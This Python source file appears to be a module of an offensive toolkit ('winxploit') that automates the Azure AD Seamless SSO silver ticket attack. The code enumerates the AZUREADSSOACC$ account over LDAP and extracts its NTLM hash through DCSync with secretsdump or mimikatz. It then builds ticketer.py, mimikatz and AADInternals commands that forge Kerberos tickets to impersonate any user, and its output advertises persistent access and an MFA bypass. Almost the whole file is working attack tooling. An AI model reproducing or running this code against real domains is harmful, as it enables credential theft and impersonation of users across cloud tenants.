"""
winxploit.modules.ad.azure.seamless_sso - Seamless SSO Silver Ticket
======================================================================

Abuses Azure AD Seamless SSO by extracting the AZUREADSSOACC$
computer account's NTLM hash and forging Kerberos service tickets
to ``aadg.windows.net.nsatc.net``.

The AZUREADSSOACC$ account password never changes automatically.
With its NTLM hash, an attacker can forge silver tickets to
impersonate any Azure AD user without knowing their password.

MITRE ATT&CK: T1558.002 (Steal or Forge Kerberos Tickets: Silver Ticket)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import CheckResult, ModuleResult
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# AZUREADSSOACC$ LDAP filter.
_AZUREADSSOACC_FILTER = "(samAccountName=AZUREADSSOACC$)"

# LDAP attributes to query for AZUREADSSOACC$.
_SSO_ATTRIBUTES = [
    "cn",
    "samAccountName",
    "objectSid",
    "pwdLastSet",
    "whenCreated",
    "whenChanged",
    "servicePrincipalName",
    "msDS-SupportedEncryptionTypes",
]

# Target SPN for Seamless SSO silver ticket.
_SSO_TARGET_SPN = "HTTP/aadg.windows.net.nsatc.net"

# Alternative SPNs that may be present.
_SSO_ALTERNATIVE_SPNS = [
    "HTTP/aadg.windows.net.nsatc.net",
    "HTTP/autologon.microsoftazuread-sso.com",
]

# Kerberos encryption types.
_RC4_ETYPE = 23
_AES256_ETYPE = 18


class SeamlessSSOAbuse(BaseModule):
    """Abuse Azure AD Seamless SSO by extracting the AZUREADSSOACC$
    computer account hash and forging silver tickets.

    With the NTLM hash of AZUREADSSOACC$, silver tickets can be
    forged for any Azure AD user, granting access to Azure AD
    resources without knowing the user's password.

    Typical usage::

        use ad/azure/seamless_sso
        set DOMAIN corp.local
        set DC_HOST 10.0.0.1
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set TARGET_USER admin@corp.local
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/azure/seamless_sso"
    description = (
        "Abuse Azure AD Seamless SSO -- extract AZUREADSSOACC$ hash "
        "and forge silver tickets for Azure AD user impersonation"
    )
    authors = [
        "Dirk-jan Mollema (@_dirkjan)",
        "Adam Chester (@_xpn_)",
        "Dr. Nestori Syynimaa (@DrAzureAD)",
        "Hackchive Labs",
    ]
    references = [
        "https://dirkjanm.io/abusing-azure-ad-sso-with-the-primary-refresh-token/",
        "https://aadinternals.com/post/seamless-sso/",
        "https://attack.mitre.org/techniques/T1558/002/",
        "https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/how-to-connect-sso",
    ]
    mitre_attack = ["T1558.002"]
    target_os = ["Windows"]
    required_privileges = ["DOMAIN_ADMIN"]
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "LDAP query for AZUREADSSOACC$ computer account",
        "DCSync replication request for AZUREADSSOACC$ (if hash not provided)",
        "Kerberos TGS-REQ with forged silver ticket",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DC_HOST",
            description="Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for LDAP / DCSync authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_USER",
            description="Azure AD user UPN to impersonate (e.g. admin@corp.onmicrosoft.com)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="AZUREADSSOACC_HASH",
            description="Pre-extracted NTLM hash of AZUREADSSOACC$ (skip DCSync if provided)",
            option_type=OptionType.STRING,
            required=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify AZUREADSSOACC$ exists in Active Directory via LDAP."""
        domain = sanitize_command_arg(self.get_option("DOMAIN"))
        dc_host = sanitize_command_arg(self.get_option("DC_HOST"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = self.get_option("PASSWORD")
        if password:
            sanitize_command_arg(password)

        domain_dn = _domain_to_dn(domain)

        ps_sso = _build_ldap_search_ps(
            dc_host, domain, username, password or "",
            domain_dn, _AZUREADSSOACC_FILTER,
            "cn,samAccountName,pwdLastSet",
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_sso}"'
            )
            output = result if isinstance(result, str) else result.stdout
            entries = _parse_ldap_results(output)

            if entries:
                pwd_last_set = entries[0].get("pwdLastSet", "unknown")
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"AZUREADSSOACC$ computer account found in AD. "
                        f"Password last set: {pwd_last_set}. "
                        "Seamless SSO silver ticket attack is possible."
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.9,
                details=(
                    "AZUREADSSOACC$ account not found -- "
                    "Seamless SSO is not configured for this domain"
                ),
                requirements=["Azure AD Seamless SSO must be enabled"],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"LDAP query for AZUREADSSOACC$ failed: {exc}",
                requirements=[
                    "LDAP access to domain controller",
                    "Valid domain credentials",
                ],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute Seamless SSO silver ticket attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        domain = sanitize_command_arg(self.get_option("DOMAIN"))
        dc_host = sanitize_command_arg(self.get_option("DC_HOST"))
        username = sanitize_command_arg(self.get_option("USERNAME"))
        password = self.get_option("PASSWORD")
        if password:
            password = sanitize_command_arg(password)
        target_user = sanitize_command_arg(self.get_option("TARGET_USER"))
        provided_hash = self.get_option("AZUREADSSOACC_HASH")

        output_lines.append("=" * 72)
        output_lines.append("  Seamless SSO Silver Ticket Attack")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Domain:       {domain}")
        output_lines.append(f"  DC:           {dc_host}")
        output_lines.append(f"  Target user:  {target_user}")
        if provided_hash:
            output_lines.append("  Hash:         Provided (skipping DCSync)")
        output_lines.append("")

        structured: dict[str, Any] = {
            "domain": domain,
            "dc_host": dc_host,
            "target_user": target_user,
            "azureadssoacc": {},
            "ntlm_hash": "",
            "silver_ticket": {},
        }

        try:
            # ---------------------------------------------------------------
            # Phase 1: AZUREADSSOACC$ enumeration
            # ---------------------------------------------------------------
            output_lines.append("[*] Phase 1: AZUREADSSOACC$ account enumeration ...")
            output_lines.append("")
            await self._enumerate_sso_account(
                session, domain, dc_host, username, password or "",
                output_lines, structured,
            )

            # ---------------------------------------------------------------
            # Phase 2: Hash extraction (DCSync or provided)
            # ---------------------------------------------------------------
            output_lines.append("[*] Phase 2: NTLM hash extraction ...")
            output_lines.append("")

            if provided_hash:
                safe_hash = sanitize_command_arg(provided_hash)
                structured["ntlm_hash"] = safe_hash
                output_lines.append(f"  [+] Using provided hash: {safe_hash[:8]}...")
            else:
                await self._extract_hash_dcsync(
                    session, domain, dc_host, username, password or "",
                    output_lines, structured,
                )

            # ---------------------------------------------------------------
            # Phase 3: Silver ticket forging
            # ---------------------------------------------------------------
            output_lines.append("[*] Phase 3: Silver ticket construction ...")
            output_lines.append("")
            await self._forge_silver_ticket(
                session, domain, target_user, output_lines, structured,
            )

            # ---------------------------------------------------------------
            # Summary
            # ---------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  SEAMLESS SSO ATTACK RESULTS")
            output_lines.append("=" * 72)

            sso_acct = structured.get("azureadssoacc", {})
            if sso_acct:
                output_lines.append(
                    f"  Account:          {sso_acct.get('sam_account_name', 'AZUREADSSOACC$')}"
                )
                output_lines.append(
                    f"  Password age:     {sso_acct.get('pwd_last_set', 'unknown')}"
                )

            if structured.get("ntlm_hash"):
                output_lines.append(f"  NTLM hash:        {structured['ntlm_hash'][:8]}...")
            else:
                output_lines.append("  NTLM hash:        Not extracted")

            ticket = structured.get("silver_ticket", {})
            if ticket.get("command"):
                output_lines.append("  Silver ticket:    Command generated")
            else:
                output_lines.append("  Silver ticket:    Not generated")

            output_lines.append("")
            output_lines.append("  Impact:")
            output_lines.append(
                "    - Impersonate ANY Azure AD user for cloud resource access"
            )
            output_lines.append(
                "    - AZUREADSSOACC$ password never auto-rotates (persistent access)"
            )
            output_lines.append(
                "    - Bypass MFA for Seamless SSO-enabled applications"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("Seamless SSO attack failed: %s", exc)
            return ModuleResult.failure(
                error=f"Seamless SSO attack failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            mitre_techniques_used=["T1558.002"],
            next_recommended=[
                "ad/azure/prt_theft",
                "ad/azure/enumerator",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Phase 1: AZUREADSSOACC$ enumeration
    # ======================================================================

    async def _enumerate_sso_account(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        username: str,
        password: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Query LDAP for AZUREADSSOACC$ account details."""
        domain_dn = _domain_to_dn(domain)

        ps_sso = _build_ldap_search_ps(
            dc_host, domain, username, password,
            domain_dn, _AZUREADSSOACC_FILTER,
            ",".join(_SSO_ATTRIBUTES),
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_sso}"'
            )
            raw = result if isinstance(result, str) else result.stdout
            entries = _parse_ldap_results(raw)

            if entries:
                entry = entries[0]
                sso_info = {
                    "sam_account_name": entry.get("samAccountName", "AZUREADSSOACC$"),
                    "object_sid": entry.get("objectSid", ""),
                    "pwd_last_set": entry.get("pwdLastSet", ""),
                    "when_created": entry.get("whenCreated", ""),
                    "when_changed": entry.get("whenChanged", ""),
                    "spns": entry.get("servicePrincipalName", ""),
                    "encryption_types": entry.get("msDS-SupportedEncryptionTypes", ""),
                }
                structured["azureadssoacc"] = sso_info

                output_lines.append("  [+] AZUREADSSOACC$ account details:")
                output_lines.append(f"      SID:              {sso_info['object_sid']}")
                output_lines.append(f"      Password last set: {sso_info['pwd_last_set']}")
                output_lines.append(f"      Created:          {sso_info['when_created']}")
                output_lines.append(f"      SPNs:             {sso_info['spns']}")
                output_lines.append(f"      Enc types:        {sso_info['encryption_types']}")

                output_lines.append("")
                output_lines.append(
                    "  [!] AZUREADSSOACC$ password does NOT auto-rotate!"
                )
                output_lines.append(
                    "  [!] Once extracted, the hash provides persistent access"
                )
            else:
                output_lines.append("  [-] AZUREADSSOACC$ not found in domain")

        except Exception as exc:
            output_lines.append(f"  [!] AZUREADSSOACC$ enumeration error: {exc}")
            _logger.debug("SSO account enumeration failed: %s", exc, exc_info=True)

        output_lines.append("")

    # ======================================================================
    # Phase 2: DCSync hash extraction
    # ======================================================================

    async def _extract_hash_dcsync(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        username: str,
        password: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Extract AZUREADSSOACC$ NTLM hash via DCSync."""
        output_lines.append(
            "  [*] Attempting DCSync for AZUREADSSOACC$ ..."
        )

        # Use Impacket's secretsdump or mimikatz for DCSync.
        # Document the commands needed.
        safe_domain = sanitize_command_arg(domain)
        safe_dc = sanitize_command_arg(dc_host)
        safe_user = sanitize_command_arg(username)

        # Try secretsdump.py first.
        secretsdump_cmd = (
            f"secretsdump.py '{safe_domain}/{safe_user}:{password}@{safe_dc}' "
            f"-just-dc-user 'AZUREADSSOACC$' -just-dc-ntlm"
        )

        output_lines.append(f"  [*] DCSync command: {secretsdump_cmd}")

        try:
            result = await session.execute(secretsdump_cmd)
            raw = result if isinstance(result, str) else result.stdout

            # Parse NTLM hash from secretsdump output.
            # Format: AZUREADSSOACC$:1234:aad3b435...:ntlmhash:::
            for line in raw.splitlines():
                line = line.strip()
                if "AZUREADSSOACC$" in line.upper() and ":::" in line:
                    parts = line.split(":")
                    if len(parts) >= 4:
                        ntlm_hash = parts[3]
                        structured["ntlm_hash"] = ntlm_hash
                        output_lines.append(
                            f"  [+] AZUREADSSOACC$ NTLM hash extracted: {ntlm_hash[:8]}..."
                        )
                        break

            if not structured.get("ntlm_hash"):
                output_lines.append(
                    "  [-] Could not parse NTLM hash from DCSync output"
                )
                output_lines.append(
                    "  [*] Alternative: Use mimikatz lsadump::dcsync "
                    "/user:AZUREADSSOACC$ /domain:" + safe_domain
                )

        except Exception as exc:
            output_lines.append(f"  [!] DCSync error: {exc}")
            output_lines.append(
                "  [*] Manual DCSync commands:"
            )
            output_lines.append(f"      {secretsdump_cmd}")
            output_lines.append(
                f"      mimikatz: lsadump::dcsync /user:AZUREADSSOACC$ "
                f"/domain:{safe_domain}"
            )
            _logger.debug("DCSync failed: %s", exc, exc_info=True)

        output_lines.append("")

    # ======================================================================
    # Phase 3: Silver ticket forging
    # ======================================================================

    async def _forge_silver_ticket(
        self,
        session: Any,
        domain: str,
        target_user: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Forge a silver ticket for Azure AD Seamless SSO."""
        ntlm_hash = structured.get("ntlm_hash", "")
        sso_acct = structured.get("azureadssoacc", {})
        domain_sid = sso_acct.get("object_sid", "")

        safe_domain = sanitize_command_arg(domain)
        safe_target = sanitize_command_arg(target_user)

        if not ntlm_hash:
            output_lines.append(
                "  [-] No NTLM hash available -- cannot forge silver ticket"
            )
            output_lines.append(
                "  [*] Provide the hash via AZUREADSSOACC_HASH option "
                "or use DCSync to extract it"
            )
            output_lines.append("")
            return

        # Document silver ticket creation commands.
        output_lines.append("  [*] Silver ticket parameters:")
        output_lines.append(f"      Target SPN:   {_SSO_TARGET_SPN}")
        output_lines.append(f"      Domain:       {safe_domain}")
        output_lines.append(f"      Target user:  {safe_target}")
        output_lines.append(f"      NTLM hash:    {ntlm_hash[:8]}...")
        output_lines.append("")

        # Impacket ticketer command.
        ticketer_cmd = (
            f"ticketer.py -nthash {ntlm_hash} "
            f"-domain-sid {domain_sid or '<DOMAIN_SID>'} "
            f"-domain {safe_domain} "
            f"-spn {_SSO_TARGET_SPN} "
            f"{safe_target}"
        )

        # Mimikatz command.
        mimikatz_cmd = (
            f"kerberos::golden "
            f"/user:{safe_target} "
            f"/domain:{safe_domain} "
            f"/sid:{domain_sid or '<DOMAIN_SID>'} "
            f"/rc4:{ntlm_hash} "
            f"/target:aadg.windows.net.nsatc.net "
            f"/service:HTTP "
            f"/ptt"
        )

        # AADInternals command.
        aadinternals_cmd = (
            f"New-AADIntKerberosTicket "
            f"-SidString '{domain_sid or '<DOMAIN_SID>'}' "
            f"-Hash '{ntlm_hash}' "
            f"-UserPrincipalName '{safe_target}'"
        )

        ticket_info = {
            "target_spn": _SSO_TARGET_SPN,
            "target_user": safe_target,
            "command": ticketer_cmd,
            "mimikatz_command": mimikatz_cmd,
            "aadinternals_command": aadinternals_cmd,
        }
        structured["silver_ticket"] = ticket_info

        output_lines.append("  [*] Impacket ticketer.py command:")
        output_lines.append(f"      {ticketer_cmd}")
        output_lines.append("")
        output_lines.append("  [*] Mimikatz command:")
        output_lines.append(f"      {mimikatz_cmd}")
        output_lines.append("")
        output_lines.append("  [*] AADInternals command:")
        output_lines.append(f"      {aadinternals_cmd}")
        output_lines.append("")

        output_lines.append("  [*] Usage after ticket creation:")
        output_lines.append(
            "    1. Import ticket: export KRB5CCNAME=<target>.ccache"
        )
        output_lines.append(
            "    2. Use ticket to access Azure AD as the target user"
        )
        output_lines.append(
            "    3. The ticket works for Seamless SSO-enabled apps"
        )
        output_lines.append(
            "    4. MFA is bypassed for Seamless SSO authentication"
        )

        output_lines.append("")


# ---------------------------------------------------------------------------
# Module-level helper functions
# ---------------------------------------------------------------------------


def _domain_to_dn(domain: str) -> str:
    """Convert a dotted domain name to an LDAP distinguished name.

    Example: ``corp.local`` -> ``DC=corp,DC=local``
    """
    return ",".join(f"DC={part}" for part in domain.split("."))


def _build_ldap_search_ps(
    dc: str,
    domain: str,
    username: str,
    password: str,
    search_base: str,
    ldap_filter: str,
    attributes: str,
) -> str:
    """Build a PowerShell one-liner for LDAP search."""
    attr_list = ", ".join(f"'{a.strip()}'" for a in attributes.split(","))

    ps = (
        f"$entry = New-Object System.DirectoryServices.DirectoryEntry("
        f"'LDAP://{dc}/{search_base}', "
        f"'{domain}\\\\{username}', '{password}'); "
        f"$searcher = New-Object System.DirectoryServices.DirectorySearcher($entry); "
        f"$searcher.Filter = '{ldap_filter}'; "
        f"$searcher.SearchScope = 'Subtree'; "
        f"@({attr_list}) | ForEach-Object {{ $searcher.PropertiesToLoad.Add($_) | Out-Null }}; "
        f"$results = $searcher.FindAll(); "
        f"foreach ($r in $results) {{ "
        f"Write-Output '---ENTRY---'; "
        f"foreach ($p in $r.Properties.PropertyNames) {{ "
        f"Write-Output \"$p=$($r.Properties[$p][0])\" "
        f"}} }} "
    )
    return ps


def _parse_ldap_results(raw: str) -> list[dict[str, str]]:
    """Parse the ``---ENTRY---`` delimited output from our PS LDAP search."""
    entries: list[dict[str, str]] = []
    current: dict[str, str] = {}

    for line in raw.splitlines():
        line = line.strip()
        if line == "---ENTRY---":
            if current:
                entries.append(current)
            current = {}
        elif "=" in line:
            key, _, value = line.partition("=")
            current[key.strip()] = value.strip()

    if current:
        entries.append(current)

    return entries
